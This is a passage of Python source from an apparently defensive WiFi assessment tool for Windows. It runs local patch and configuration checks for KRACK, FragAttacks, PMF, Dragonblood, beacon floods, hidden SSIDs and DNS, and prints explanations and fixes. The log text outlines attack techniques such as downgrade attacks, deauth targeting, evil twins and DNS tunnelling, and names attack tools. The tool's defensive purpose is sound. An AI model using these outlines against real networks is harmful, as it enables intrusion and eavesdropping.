        log("  Exploits WPA2 4-way handshake design flaw")
        log("  Attacker replays Message 3 of the handshake")
        log("  Forces client to reinstall an already-in-use encryption key")
        log("  Resets nonce and replay counter to zero")
        log("  Allows decryption, replay, forgery of packets")
        log("")
        log("  CVEs (10 total):")
        log("    CVE-2017-13077: 4-way handshake key reinstall (STK)")
        log("    CVE-2017-13078: 4-way handshake key reinstall (GTK)")
        log("    CVE-2017-13079: 4-way handshake key reinstall (IGTK)")
        log("    CVE-2017-13080: Group key handshake (GTK)")
        log("    CVE-2017-13081: Group key handshake (IGTK)")
        log("    CVE-2017-13082: Fast BSS Transition (FT) handshake")
        log("    CVE-2017-13084: PeerKey handshake (STK)")
        log("    CVE-2017-13086: TDLS handshake (TPK)")
        log("    CVE-2017-13087: 802.11r (FT) handshake (GTK)")
        log("    CVE-2017-13088: 802.11r (FT) handshake (IGTK)")
        log("")
        log("  Affected: ALL WPA2 devices (Windows, Linux, Android, iOS, macOS)")
        log("  Android 6.0+ particularly vulnerable (wpa_supplicant bug)\n")

        # STEP 1: Check encryption status
        log("=" * 50)
        log("STEP 1: Encryption Analysis")
        log(f"  Network: {ssid}")
        log(f"  Authentication: {auth}")
        log(f"  Encryption: {encryption}")
        if 'wpa2' in auth and 'wpa3' not in auth:
            log("  WPA2 DETECTED - Theoretically vulnerable to KRACK")
            log("  But: requires UNPATCHED client device")
            log("  Most modern clients are patched (post Oct 2017)")
        elif 'wpa3' in auth:
            log("  WPA3-SAE: NOT vulnerable to KRACK")
            log("  SAE dragonfly handshake is fundamentally different")
        elif 'wep' in auth or 'open' in auth:
            log("  WEP/Open: Already trivially broken, KRACK is irrelevant")
        else:
            log("  Check router encryption settings")

        # STEP 2: Check Windows patch status
        log(f"\n{'='*50}")
        log("STEP 2: Checking Windows KRACK Patch Status (Live)")
        log("  Checking installed Windows updates for KRACK patches...\n")

        if self.task_control and self.task_control.is_cancelled():
            log("  [CANCELLED by user]")
            return self._fix_section("KRACK Assessment", ["Demo cancelled by user"])

        patched = False
        try:
            result = subprocess.run(['wmic', 'qfe', 'get', 'HotFixID'],
                                  capture_output=True, text=True, timeout=15)
            krack_kbs = ['KB4041676', 'KB4041681', 'KB4041691', 'KB4041678',
                        'KB4041689', 'KB4041690', 'KB4041679']
            found_kbs = []
            for kb in krack_kbs:
                if kb in result.stdout:
                    found_kbs.append(kb)

            if found_kbs:
                patched = True
                log(f"  KRACK PATCHES INSTALLED:")
                for kb in found_kbs:
                    log(f"    {kb} - Found")
                log(f"\n  STATUS: Windows is PATCHED against KRACK")
            else:
                log("  No specific KRACK KBs found (may have later cumulative update)")
                log("  Checking for post-Oct 2017 security updates...")

                # Fallback: check via dism
                result2 = subprocess.run(
                    ['dism', '/online', '/get-packages', '/format:table'],
                    capture_output=True, text=True, timeout=20)
                if 'Security Update' in result2.stdout:
                    log("  Security updates found - system likely patched")
                    patched = True
                else:
                    log("  WARNING: Could not verify patch status")
                    log("  Run Windows Update immediately")
        except Exception as e:
            log(f"  WMI check: {str(e)[:60]}")
            log("  Try running as Administrator for full patch check")

        # STEP 3: Router-side check
        log(f"\n{'='*50}")
        log("STEP 3: Router-Side Protection Check")
        log("  Router patches for KRACK:")
        log("  - Update router firmware to post-Oct 2017 version")
        log("  - Check router admin panel: Administration > Firmware Update")
        log("  - Most routers auto-patched via ISP updates")
        log("")
        log("  Check 802.11r (Fast BSS Transition):")
        try:
            result = subprocess.run(['netsh', 'wlan', 'show', 'networks', 'mode=bssid'],
                                  capture_output=True, text=True, timeout=15)
            in_target = False
            for line in result.stdout.split('\n'):
                line_s = line.strip()
                if ssid.lower() in line_s.lower() and 'SSID' in line_s:
                    in_target = True
                elif in_target and 'SSID' in line_s:
                    in_target = False
                if in_target:
                    if '802.11r' in line_s or 'FT' in line_s:
                        log(f"  [DETECTED] {line_s}")
                        log("  Fast Transition enabled - CVE-2017-13082 risk if unpatched")
                    if '802.11w' in line_s:
                        log(f"  [DETECTED] {line_s}")
                        log("  PMF enabled - provides partial protection")
        except Exception as e:
            log(f"  Scan error: {str(e)[:60]}")

        fixes = [
            "Ensure ALL client devices are patched (Windows Update, iOS/macOS update, Android security patch)",
            "Upgrade router firmware to latest version",
            "Migrate to WPA3-SAE (KRACK-resistant by design)",
            "Disable 802.11r (Fast Transition) if not needed",
            "Enable 802.11w (PMF) as additional protection layer",
            "Regular vulnerability scanning for unpatched IoT devices"
        ]
        return self._fix_section("KRACK Assessment", fixes,
                                 result_type="vulnerable" if not patched else "secure",
                                 found_data={'patched': patched})

    def demo_fragattack_assessment(self, network, log):
        """Demonstrate FragAttacks (Fragment and Forge Attacks) detection."""
        ssid = network.get('ssid', 'Unknown')
        auth = network.get('authentication', '').lower()

        log(self._banner(f"LIVE DEMO: FRAGATTACKS on '{ssid}'"))
        log("=" * 50)
        log("HOW FRAGATTACK ASSESSMENT WORKS:")
        log("  Discovered by Mathy Vanhoef (2021) - same researcher as KRACK")
        log("  Affects ALL WiFi devices since 1997 (design flaws)")
        log("  12 CVEs: CVE-2020-24586 through CVE-2020-26147")
        log("")
        log("  THREE DESIGN FLAWS:")
        log("  1. Frame Aggregation: Attacker injects plaintext frame into")
        log("     aggregated A-MSDU, victim treats it as part of encrypted stream")
        log("  2. Frame Fragmentation: Attacker fragments malicious packet,")
        log("     victim reassembles with legitimate encrypted fragments")
        log("  3. Broadcast Fragment: Attacker sends plaintext fragment that")
        log("     gets reassembled with broadcast frame, bypassing NAT/firewall")
        log("")
        log("  IMPACT:")
        log("  - Inject malicious DNS to redirect traffic")
        log("  - Exfiltrate data by injecting ICMP ping with victim's data")
        log("  - Bypass NAT/firewall to attack LAN devices from internet\n")

        # STEP 1: Check WiFi driver version
        log("=" * 50)
        log("STEP 1: Checking WiFi Driver Version (Live)")
        log("  FragAttack patches are in driver updates post-May 2021\n")

        if self.task_control and self.task_control.is_cancelled():
            log("  [CANCELLED by user]")
            return self._fix_section("FragAttack Assessment", ["Demo cancelled by user"])

        driver_patched = False
        try:
            result = subprocess.run(['netsh', 'wlan', 'show', 'drivers'],
                                  capture_output=True, text=True, timeout=10)
            for line in result.stdout.split('\n'):
                line_s = line.strip()
                if any(k in line_s for k in ['Driver', 'Version', 'Date', 'Vendor', 'Provider']):
                    log(f"  {line_s}")
                if 'Date' in line_s:
                    m = re.search(r'(\d{1,2})[-/](\d{1,2})[-/](\d{4})', line_s)
                    if m:
                        month, day, year = int(m.group(1)), int(m.group(2)), int(m.group(3))
                        if year > 2021 or (year == 2021 and month >= 5):
                            driver_patched = True
                            log(f"  Driver date: {m.group(0)} - POST FragAttack patches")

            if driver_patched:
                log(f"\n  STATUS: WiFi driver appears up-to-date")
            else:
                log(f"\n  STATUS: WiFi driver may need update")
                log(f"  Check Windows Update or manufacturer website")
        except Exception as e:
            log(f"  Driver check error: {str(e)[:80]}")

        # STEP 2: Check Windows update history
        log(f"\n{'='*50}")
        log("STEP 2: Checking Windows Update History")
        log("  May 2021 Patch Tuesday included FragAttack fixes\n")
        try:
            result = subprocess.run(
                ['powershell', '-Command',
                 'Get-HotFix | Where-Object {$_.InstalledOn -gt [datetime]"2021-05-01"} | Select-Object -First 10 HotFixID,InstalledOn | Format-Table -AutoSize'],
                capture_output=True, text=True, timeout=20)
            if result.stdout.strip():
                log("  Recent updates installed:")
                for line in result.stdout.strip().split('\n')[:12]:
                    if line.strip():
                        log(f"    {line.strip()}")
                log(f"\n  If updates from May 2021+ are present, system is likely patched")
            else:
                log("  Could not retrieve update history")
        except Exception as e:
            log(f"  Update check: {str(e)[:60]}")

        # STEP 3: Router firmware check
        log(f"\n{'='*50}")
        log("STEP 3: Router Firmware Assessment")
        log("  Router must also be patched against FragAttacks")
        log("  Check your router admin panel:")
        log("  - Look for firmware date: May 2021 or later")
        log("  - Enable auto-update if available")
        log("  - Common router patch dates:")
        log("    TP-Link:   Firmware >= 202105xx")
        log("    Netgear:   Firmware >= 202106xx")
        log("    ASUS:      Firmware >= 3.0.0.4.386_xxxxx (2021)")
        log("    D-Link:    Firmware >= 202105xx")
        log("    Cisco:     IOS-XE >= 17.3.3 / 17.6.1")

        fixes = [
            "Update WiFi driver to latest version (Device Manager > Network Adapters)",
            "Install ALL Windows Updates (especially May 2021+)",
            "Update router firmware to post-May 2021 version",
            "Enable auto-update on router if available",
            "Use WPA3-SAE where possible (different frame handling)",
            "Segment IoT devices on separate VLAN (limit FragAttack impact)",
            "Regular vulnerability scanning for CVE-2020-24586 through 26147"
        ]
        return self._fix_section("FragAttack Assessment", fixes,
                                 result_type="vulnerable" if not driver_patched else "secure",
                                 found_data={'driver_patched': driver_patched})

    def demo_pmf_detection(self, network, log):
        """Standalone PMF (802.11w) detection demo."""
        ssid = network.get('ssid', 'Unknown')
        auth = network.get('authentication', '').lower()
        bssids = network.get('bssids', [])

        log(self._banner(f"LIVE DEMO: PMF (802.11w) DETECTION on '{ssid}'"))
        log("=" * 50)
        log("WHAT IS PMF (Protected Management Frames)?")
        log("  IEEE 802.11w-2009 amendment to 802.11 standard")
        log("  Encrypts management frames that were previously in PLAINTEXT:")
        log("    - Deauthentication frames (used to kick clients)")
        log("    - Disassociation frames (used to disconnect clients)")
        log("    - Robust Action frames (SA Query, Channel Switch)")
        log("  Uses AES-128-CMAC for cryptographic integrity")
        log("  Without PMF: ANYONE can forge deauth frames")
        log("  With PMF: Frames must be cryptographically signed\n")

        # STEP 1: Active BSSID scan for PMF
        log("=" * 50)
        log("STEP 1: Scanning for PMF Support (netsh wlan show networks mode=bssid)")
        log(f"  Target: {ssid}\n")

        if self.task_control and self.task_control.is_cancelled():
            log("  [CANCELLED by user]")
            return self._fix_section("PMF Detection", ["Demo cancelled by user"])

        pmf_detected = False
        pmf_enforced = False
        try:
            result = subprocess.run(['netsh', 'wlan', 'show', 'networks', 'mode=bssid'],
                                  capture_output=True, text=True, timeout=15)
            in_target = False
            target_lines = []
            for line in result.stdout.split('\n'):
                line_s = line.strip()
                if ssid.lower() in line_s.lower() and 'SSID' in line_s:
                    in_target = True
                elif in_target and 'SSID' in line_s and ssid.lower() not in line_s.lower():
                    in_target = False
                if in_target and line_s:
                    target_lines.append(line_s)
                    log(f"  [RAW] {line_s}")
                    if '802.11w' in line_s or 'PMF' in line_s.upper():
                        pmf_detected = True
                    if 'Management Frame Protection' in line_s:
                        pmf_detected = True

            if not target_lines:
                log(f"  Network '{ssid}' not found in scan range")
        except Exception as e:
            log(f"  Scan error: {str(e)[:80]}")

        # STEP 2: Interface check
        log(f"\n{'='*50}")
        log("STEP 2: Checking Active Connection PMF Status")
        log("  Command: netsh wlan show interfaces\n")
        try:
            iface_result = subprocess.run(['netsh', 'wlan', 'show', 'interfaces'],
                                        capture_output=True, text=True, timeout=10)
            for line in iface_result.stdout.split('\n'):
                line_s = line.strip()
                if line_s:
                    if '802.11w' in line_s or 'Management Frame' in line_s or 'PMF' in line_s.upper():
                        pmf_enforced = True
                        log(f"  [ACTIVE] {line_s}")
                    elif any(k in line_s for k in ['SSID', 'BSSID', 'State', 'Authentication', 'Cipher',
                                                     'Channel', 'Radio', 'Signal']):
                        log(f"  {line_s}")
        except Exception as e:
            log(f"  Interface check error: {str(e)[:80]}")

        # STEP 3: PMF capability matrix
        log(f"\n{'='*50}")
        log("STEP 3: PMF Capability Assessment")
        log(f"")
        log(f"  PMF MODES:")
        log(f"  ┌─────────────────┬──────────────────────────────────┐")
        log(f"  │ DISABLED (0)    │ No PMF - all frames plaintext    │")
        log(f"  │ CAPABLE (1)     │ PMF supported but not required    │")
        log(f"  │ REQUIRED (2)    │ PMF mandatory for all clients     │")
        log(f"  └─────────────────┴──────────────────────────────────┘")
        log(f"")

        if pmf_enforced:
            log(f"  STATUS: PMF REQUIRED (mode 2)")
            log(f"  All management frames are cryptographically protected")
            log(f"  Deauth attacks are BLOCKED")
            log(f"  RISK: LOW")
        elif pmf_detected:
            log(f"  STATUS: PMF CAPABLE (mode 1)")
            log(f"  Router supports PMF but doesn't require it")
            log(f"  PMF-capable clients are protected")
            log(f"  Legacy clients may still be vulnerable")
            log(f"  RISK: MEDIUM")
        else:
            log(f"  STATUS: PMF DISABLED or NOT DETECTED (mode 0)")
            log(f"  ALL management frames are sent in PLAINTEXT")
            log(f"  Deauth/disassoc attacks are trivially executable")
            log(f"  RISK: HIGH")

        log(f"\n  PMF AND WPA VERSIONS:")
        log(f"  WPA2 (802.11i-2004): PMF is OPTIONAL")
        log(f"  WPA3 (802.11ax/WiFi 6): PMF is MANDATORY")
        log(f"  WiFi 6E (6 GHz): PMF is REQUIRED by regulation")
        log(f"")
        log(f"  TRY IT YOURSELF - Test deauth vulnerability:")
        log(f"  > netsh wlan show networks mode=bssid")
        log(f"  > Look for '802.11w' in the output for your network")
        log(f"  > If absent -> vulnerable to deauth attacks")

        fixes = [
            "Set PMF to 'Required' in router: Wireless > Advanced > Protected Management Frames",
            "Upgrade to WPA3 (PMF mandatory by default)",
            "Update ALL client devices to support 802.11w",
            "Replace legacy IoT devices that don't support PMF",
            "Deploy WIDS/WIPS to detect deauth floods",
            "For enterprise: use 802.1X + PMF + WPA3-Enterprise"
        ]
        return self._fix_section("PMF Detection", fixes,
                                 result_type="vulnerable" if not pmf_detected else "secure",
                                 found_data={'pmf_detected': pmf_detected, 'pmf_enforced': pmf_enforced})

    def demo_dragonblood(self, network, log):
        """Demonstrate WPA3 Dragonblood vulnerability detection."""
        ssid = network.get('ssid', 'Unknown')
        auth = network.get('authentication', '').lower()
        encryption = network.get('encryption', '').lower()

        log(self._banner(f"LIVE DEMO: WPA3 DRAGONBLOOD on '{ssid}'"))
        log("=" * 50)
        log("HOW DRAGONBLOOD WORKS:")
        log("  Discovered by Vanhoef & Ronen (2019) - same KRACK researchers")
        log("  CVEs: CVE-2019-9494 through CVE-2019-9499")
        log("  Attacks on WPA3's SAE (Simultaneous Authentication of Equals)")
        log("  Also known as 'Dragonfly' handshake")
        log("")
        log("  ASSESSMENT VECTORS:")
        log("  1. DOWNGRADE ATTACK: Force WPA3->WPA2 (transition mode)")
        log("     Attacker spoofs WPA2-only beacon, client connects via WPA2")
        log("     Then use standard WPA2 attacks (PMKID, dictionary)")
        log("  2. SIDE-CHANNEL TIMING: Measure SAE commit processing time")
        log("     Timing differences reveal password information")
        log("     Enables offline dictionary attack without handshake")
        log("  3. CACHE-BASED SIDE CHANNEL: CPU cache access patterns")
        log("     Leak information about the password during PWE derivation")
        log("  4. DENIAL OF SERVICE: Resource exhaustion via SAE commit flood")
        log("     SAE is computationally heavy -> easy to DoS the AP\n")

        # STEP 1: Check WPA version
        log("=" * 50)
        log("STEP 1: WPA Version Analysis")
        log(f"  Network: {ssid}")
        log(f"  Authentication: {auth}")
        log(f"  Encryption: {encryption}")

        transition_mode = False
        if 'wpa3' in auth and 'wpa2' in auth:
            transition_mode = True
            log("\n  CRITICAL: WPA3 TRANSITION MODE DETECTED!")
            log("  Router advertises BOTH WPA2 and WPA3")
            log("  This is the MOST DANGEROUS configuration")
            log("  Attacker forces WPA2 downgrade + applies WPA2 attacks")
        elif 'wpa3' in auth:
            log("\n  WPA3-only detected - better than transition mode")
            log("  But: SAE implementation may still be vulnerable")
            log("  Check router firmware for Dragonblood patches")
        elif 'wpa2' in auth:
            log("\n  WPA2-only detected")
            log("  Dragonblood not applicable (SAE not in use)")
            log("  Recommend upgrading to WPA3-only (post-patch firmware)")
        else:
            log(f"\n  Encryption: {auth or 'Unknown'}")

        # STEP 2: Check for SAE hash-to-element
        log(f"\n{'='*50}")
        log("STEP 2: SAE Implementation Check")
        log("  Dragonblood exploits depend on SAE implementation:")
        log("  - Hunting-and-Pecking (HnP): Original, vulnerable to timing")
        log("  - Hash-to-Element (H2E): New, resistant to side channels")
        log("  WiFi Alliance mandated H2E in WPA3 certification (Jan 2020)\n")

        if self.task_control and self.task_control.is_cancelled():
            log("  [CANCELLED by user]")
            return self._fix_section("Dragonblood", ["Demo cancelled by user"])

        # Check netsh for WPA3 details
        try:
            result = subprocess.run(['netsh', 'wlan', 'show', 'networks', 'mode=bssid'],
                                  capture_output=True, text=True, timeout=15)
            in_target = False
            for line in result.stdout.split('\n'):
                line_s = line.strip()
                if ssid.lower() in line_s.lower() and 'SSID' in line_s:
                    in_target = True
                elif in_target and 'SSID' in line_s:
                    in_target = False
                if in_target and line_s:
                    if any(k in line_s for k in ['WPA3', 'SAE', 'Authentication', 'Cipher',
                                                   '802.11w', 'PMF', 'Transition']):
                        log(f"  [DETECTED] {line_s}")
        except Exception as e:
            log(f"  Scan error: {str(e)[:60]}")

        # STEP 3: Firmware check guidance
        log(f"\n{'='*50}")
        log("STEP 3: Router Firmware Dragonblood Patch Check")
        log("  Patches released April 2019 by WiFi Alliance")
        log("  Check your router for these minimum firmware versions:")
        log("")
        log("  KNOWN PATCHED VERSIONS:")
        log("    TP-Link:  Firmware >= 201905xx or 1.0.x Build 201905xx")
        log("    Netgear:  Firmware >= 1.0.3.x (check release notes)")
        log("    ASUS:     Firmware >= 3.0.0.4.384.xxxxx (post-Apr 2019)")
        log("    D-Link:   Firmware >= 201905xx")
        log("    Ubiquiti: UniFi >= 4.0.42+ (H2E support)")
        log("    Cisco:    IOS-XE >= 16.12.x (SAE H2E)")
        log("    MikroTik: RouterOS >= 6.45.x (wpa3 support)")
        log("")
        log("  HOW TO CHECK:")
        log("  1. Log into router admin panel")
        log("  2. Go to Administration / System / Firmware Update")
        log("  3. Check current version against list above")
        log("  4. If older -> UPDATE IMMEDIATELY")
        log("")
        log("  TRY IT YOURSELF - Test downgrade:")
        log("  > netsh wlan show networks mode=bssid")
        log("  > If your network shows both WPA2 + WPA3 -> vulnerable to downgrade")
        log("  > Set router to WPA3-ONLY (not WPA2/WPA3 mixed)")

        fixes = [
            "CRITICAL: Disable WPA3 Transition Mode - use WPA3-ONLY",
            "Update router firmware to post-April 2019 version (Dragonblood patches)",
            "Verify SAE uses Hash-to-Element (H2E), not Hunting-and-Pecking",
            "Check WiFi Alliance WPA3 certification date (post-Jan 2020 = H2E)",
            "Enable 802.11w (PMF) to block downgrade beacon spoofing",
            "Replace routers that cannot be patched (pre-2019 hardware)",
            "For enterprise: use WPA3-Enterprise with 802.1X (not SAE)"
        ]
        return self._fix_section("WPA3 Dragonblood", fixes,
                                 result_type="vulnerable" if transition_mode else "secure",
                                 found_data={'transition_mode': transition_mode})

    def demo_beacon_density_check(self, network, log):
        """Demonstrate Beacon Flood / SSID Confusion attack detection."""
        ssid = network.get('ssid', 'Unknown')

        log(self._banner(f"LIVE DEMO: BEACON FLOOD / SSID CONFUSION"))
        log("=" * 50)
        log("HOW BEACON DENSITY CHECK WORKS:")
        log("  Access points broadcast beacon frames ~10 times/second")
        log("  Each beacon contains: SSID, BSSID, channel, capabilities")
        log("  Attacker floods area with THOUSANDS of fake beacon frames")
        log("  Overwhelms wireless IDS and client network lists")
        log("  Hides real rogue AP among thousands of fake beacons")
        log("  Tools: mdk4, scapy, aireplay-ng, MDK3")
        log("")
        log("  VARIATIONS:")
        log("  1. BEACON FLOOD: Thousands of random SSIDs")
        log("  2. SSID CONFUSION: Many beacons with similar names to target")
        log("  3. PROBE RESPONSE FLOOD: Respond to ALL probe requests")
        log("     (KARMA attack - clients connect thinking it's a known network)\n")

        # STEP 1: Count real beacons in range
        log("=" * 50)
        log("STEP 1: Counting Visible Beacon Sources (Live)")
        log("  Scanning for all broadcasting access points...\n")

        if self.task_control and self.task_control.is_cancelled():
            log("  [CANCELLED by user]")
            return self._fix_section("Beacon Density", ["Demo cancelled by user"])

        beacon_count = 0
        ssid_list = []
        try:
            result = subprocess.run(['netsh', 'wlan', 'show', 'networks', 'mode=bssid'],
                                  capture_output=True, text=True, timeout=15)
            for line in result.stdout.split('\n'):
                line_s = line.strip()
                if 'SSID' in line_s and 'BSSID' not in line_s:
                    m = re.search(r':\s*(.+)$', line_s)
                    if m:
                        name = m.group(1).strip()
                        if name and name not in ssid_list:
                            ssid_list.append(name)
                if 'BSSID' in line_s:
                    beacon_count += 1

            log(f"  Networks detected: {len(ssid_list)} unique SSIDs")
            log(f"  Total BSSIDs (radios): {beacon_count}")
            log(f"")
            if ssid_list:
                log(f"  Visible networks:")
                for s in ssid_list[:15]:
                    marker = " <-- TARGET" if s.lower() == ssid.lower() else ""
                    log(f"    - {s}{marker}")
                if len(ssid_list) > 15:
                    log(f"    ... and {len(ssid_list) - 15} more")

            # Density assessment
            log(f"\n  BEACON DENSITY ASSESSMENT:")
            if beacon_count > 50:
                log(f"  VERY HIGH ({beacon_count} BSSIDs) - Dense urban/office")
                log(f"  A beacon flood attack would be hard to detect here")
            elif beacon_count > 20:
                log(f"  HIGH ({beacon_count} BSSIDs) - Typical apartment/office")
                log(f"  Moderate noise floor, flood detection possible with WIDS")
            elif beacon_count > 5:
                log(f"  MODERATE ({beacon_count} BSSIDs) - Suburban/home")
                log(f"  Anomalous beacon flood would be easily detectable")
            else:
                log(f"  LOW ({beacon_count} BSSIDs) - Quiet RF environment")
                log(f"  Any sudden increase in beacons = obvious attack")
        except Exception as e:
            log(f"  Scan error: {str(e)[:80]}")

        # STEP 2: Check for SSID confusion (similar names)
        log(f"\n{'='*50}")
        log("STEP 2: SSID Confusion Detection")
        log(f"  Checking for SSIDs similar to target '{ssid}'...\n")
        similar_found = []
        for s in ssid_list:
            if s.lower() != ssid.lower():
                # Check for substring match or Levenshtein-like similarity
                if ssid.lower() in s.lower() or s.lower() in ssid.lower():
                    similar_found.append(s)
                elif len(s) > 3 and len(ssid) > 3:
                    # Simple similarity: shared prefix
                    min_len = min(len(s), len(ssid))
                    common = sum(1 for i in range(min_len) if s[i].lower() == ssid[i].lower())
                    if common >= min_len * 0.7:
                        similar_found.append(s)

        if similar_found:
            log(f"  WARNING: {len(similar_found)} similar SSIDs found!")
            for s in similar_found[:5]:
                log(f"    - {s}")
            log(f"  SSID confusion attack would blend in easily")
        else:
            log(f"  No similar SSIDs detected (good)")

        # STEP 3: Defense explanation
        log(f"\n{'='*50}")
        log("STEP 3: Beacon Flood Defenses")
        log("")
        log("  ENTERPRISE DEFENSES:")
        log("  1. WIDS/WIPS (Wireless Intrusion Detection/Prevention)")
        log("     - Cisco: CleanAir / wIPS")
        log("     - Aruba: ARM (Adaptive Radio Management) + WIP")
        log("     - Ruckus: WIPS / ChannelFly")
        log("     - Fortinet: FortiWLM with WIDS profiles")
        log("")
        log("  2. BEACON RATE MONITORING:")
        log("     - Normal: 10 beacons/sec per AP")
        log("     - Attack: 1000+ beacons/sec (flood)")
        log("     - Alert threshold: >20 new SSIDs per minute")
        log("")
        log("  3. CLIENT-SIDE PROTECTION:")
        log("     - Disable 'Connect automatically' for open networks")
        log("     - Use known network whitelist (GPO on Windows)")
        log("     - 802.11w (PMF) for management frame validation")
        log("")
        log("  4. SPECTRUM ANALYSIS:")
        log("     - Monitor channel utilization")
        log("     - Detect abnormal frame rates per channel")
        log("     - Tools: Wi-Spy, Metageek Chanalyzer")

        fixes = [
            "Deploy WIDS/WIPS in enterprise environments",
            "Enable beacon rate monitoring (alert on >20 new SSIDs/min)",
            "Configure clients: disable auto-connect for open networks",
            "Use 802.11w (PMF) for management frame authentication",
            "Implement spectrum analysis for channel utilization monitoring",
            "Segment guest WiFi on separate VLAN with client isolation",
            "Regular RF site surveys to establish baseline beacon density"
        ]
        return self._fix_section("Beacon Flood / SSID Confusion", fixes)

    def demo_hidden_ssid(self, network, log):
        """Demonstrate that Hidden SSIDs are NOT secure."""
        ssid = network.get('ssid', 'Unknown')
        bssids = network.get('bssids', [])

        log(self._banner(f"LIVE DEMO: HIDDEN SSID EXPOSURE"))
        log("=" * 50)
        log("THE HIDDEN SSID MYTH:")
        log("  Many users think hiding their SSID improves security")
        log("  REALITY: Hidden SSIDs provide ZERO security benefit")
        log("  The SSID is transmitted in MULTIPLE frame types:")
        log("    - Probe Requests (client -> AP: 'Are you there?')")
        log("    - Probe Responses (AP -> client: 'Yes, I am SSID X')")
        log("    - Association Requests (client -> AP: 'Connect me')")
        log("    - Reassociation Requests (roaming between APs)")
        log("  Any passive sniffer can see the SSID immediately")
        log("  Hidden SSIDs actually make your network LESS secure:")
        log("    - Clients broadcast probe requests everywhere asking for it")
        log("    - Reveals your network name at coffee shops, airports, etc.")
        log("    - KARMA/Evil Twin attacks exploit these probe requests\n")

        # STEP 1: Scan and find hidden SSIDs
        log("=" * 50)
        log("STEP 1: Scanning for Hidden Networks (Live)")
        log("  Command: netsh wlan show networks mode=bssid")
        log("  Hidden SSIDs show as empty/blank name but WITH BSSID\n")

        if self.task_control and self.task_control.is_cancelled():
            log("  [CANCELLED by user]")
            return self._fix_section("Hidden SSID", ["Demo cancelled by user"])

        hidden_found = []
        try:
            result = subprocess.run(['netsh', 'wlan', 'show', 'networks', 'mode=bssid'],
                                  capture_output=True, text=True, timeout=15)
            current_ssid = None
            current_bssid = None
            for line in result.stdout.split('\n'):
                line_s = line.strip()
                if 'SSID' in line_s and 'BSSID' not in line_s:
                    m = re.search(r':\s*(.*)$', line_s)
                    current_ssid = m.group(1).strip() if m else ''
                    if current_ssid == '':
                        current_ssid = None  # Hidden
                if 'BSSID' in line_s:
                    m = re.search(r'([0-9a-fA-F]{2}[:\\-]){5}[0-9a-fA-F]{2}', line_s)
                    if m:
                        current_bssid = m.group(0)
                        if current_ssid is None and current_bssid:
                            hidden_found.append(current_bssid)
                            log(f"  [HIDDEN] BSSID: {current_bssid} - SSID: <blank>")
                if line_s and current_ssid and current_bssid:
                    log(f"  [VISIBLE] SSID: {current_ssid} - BSSID: {current_bssid}")
                    current_ssid = None; current_bssid = None
        except Exception as e:
            log(f"  Scan error: {str(e)[:80]}")

        if hidden_found:
            log(f"\n  FOUND {len(hidden_found)} HIDDEN NETWORKS!")
            log(f"  These networks think they're hidden but we can SEE them")
            log(f"  Each has a unique BSSID (MAC address) fully visible")
        else:
            log(f"\n  No hidden networks detected in range")

        # STEP 2: Show that our target is visible even if "hidden"
        log(f"\n{'='*50}")
        log("STEP 2: Why Hidden SSIDs Fail")
        if bssids:
            log(f"  Target network: {ssid}")
            log(f"  Even if '{ssid}' were hidden, we still see:")
            for b in bssids[:2]:
                log(f"    BSSID (MAC):  {b.get('bssid', 'N/A')}")
                log(f"    Channel:      {b.get('channel', 'N/A')}")
                log(f"    Signal:       {b.get('signal', 'N/A')}")
                log(f"    Radio Type:   {b.get('radio type', 'N/A')}")
            log(f"")
            log(f"  With just the BSSID, an attacker can:")
            log(f"    1. Target deauth attacks at that MAC address")
            log(f"    2. Send directed probe requests to discover the SSID")
            log(f"    3. Wait for a client to send a probe request (SSID revealed)")
            log(f"    4. Create an evil twin with the discovered SSID")

        # STEP 3: Probe request exposure
        log(f"\n{'='*50}")
        log("STEP 3: The Probe Request Problem")
        log("  When you leave home with your phone/laptop:")
        log("  Your device continuously sends: 'Is SSID X available?'")
        log("  These probe requests are BROADCAST everywhere you go")
        log("")
        log("  ASSESSMENT SCENARIO:")
        log("  1. Attacker at coffee shop captures probe requests")
        log("  2. Sees your phone asking for 'MyHomeNetwork'")
        log("  3. Creates evil twin named 'MyHomeNetwork'")
        log("  4. Your phone auto-connects -> MITM attack")
        log("")
        log("  With a BROADCAST SSID, your phone doesn't need to probe")
        log("  It just listens for beacons - more private!")
        log("")
        log("  TRY IT YOURSELF - See probe requests:")
        log("  > netsh trace start scenario=wlan capture=yes")
        log("  > Wait 30 seconds, then: netsh trace stop")
        log("  > Open in Wireshark, filter: wlan.fc.type_subtype == 0x04")
        log("  > See all probe requests your device is broadcasting")

        fixes = [
            "Broadcast your SSID - hiding it provides ZERO security",
            "Hiding SSID makes your devices broadcast it everywhere (less private)",
            "Use WPA3-SAE with strong password for actual security",
            "Disable auto-connect for open/saved networks when traveling",
            "Use a VPN on untrusted networks",
            "802.11w (PMF) protects management frames regardless of SSID visibility"
        ]
        return self._fix_section("Hidden SSID Exposure", fixes)

    def demo_dns_security(self, network, log):
        """Demonstrate DNS security analysis and leak testing."""
        ssid = network.get('ssid', 'Unknown')

        log(self._banner(f"LIVE DEMO: DNS SECURITY ANALYSIS"))
        log("=" * 50)
        log("HOW DNS SECURITY WORKS:")
        log("  DNS translates domain names to IP addresses")
        log("  ASSESSMENT VECTORS:")
        log("  1. DNS HIJACKING: Attacker changes DNS server to malicious one")
        log("     All your traffic gets redirected to fake websites")
        log("  2. DNS SPOOFING/POISONING: Inject fake DNS responses")
        log("     Victim visits 'bank.com' but reaches attacker's server")
        log("  3. DNS TUNNELING: Encode data in DNS queries to exfiltrate")
        log("     Bypasses firewalls (DNS is rarely blocked)")
        log("  4. DNS REBINDING: Bypass same-origin policy in browsers")
        log("     Attack internal services from the internet")
        log("  5. DNS AMPLIFICATION DDoS: Small query -> large response")
        log("     Use your DNS server to attack others\n")

        # STEP 1: Identify current DNS server
        log("=" * 50)
        log("STEP 1: DNS Server Identification (Live)")
        log("  Checking current DNS configuration...\n")

        if self.task_control and self.task_control.is_cancelled():
            log("  [CANCELLED by user]")
            return self._fix_section("DNS Security", ["Demo cancelled by user"])

        dns_servers = []
        dns_secure = False
        try:
            # nslookup method
            result = subprocess.run(['nslookup', 'google.com'],
                                  capture_output=True, text=True, timeout=10)
            log("  [nslookup output]:")
            for line in result.stdout.split('\n'):
                line_s = line.strip()
                if line_s and ('Server' in line_s or 'Address' in line_s or 'Name' in line_s):
                    log(f"    {line_s}")

            dns = re.findall(r'(\d+\.\d+\.\d+\.\d+)', result.stdout)
            if dns:
                dns_servers.append(dns[0])
                log(f"\n  Primary DNS: {dns[0]}")

            # ipconfig method
            result2 = subprocess.run(['ipconfig', '/all'], capture_output=True, text=True, timeout=10)
            in_dns = False
            for line in result2.stdout.split('\n'):
                line_s = line.strip()
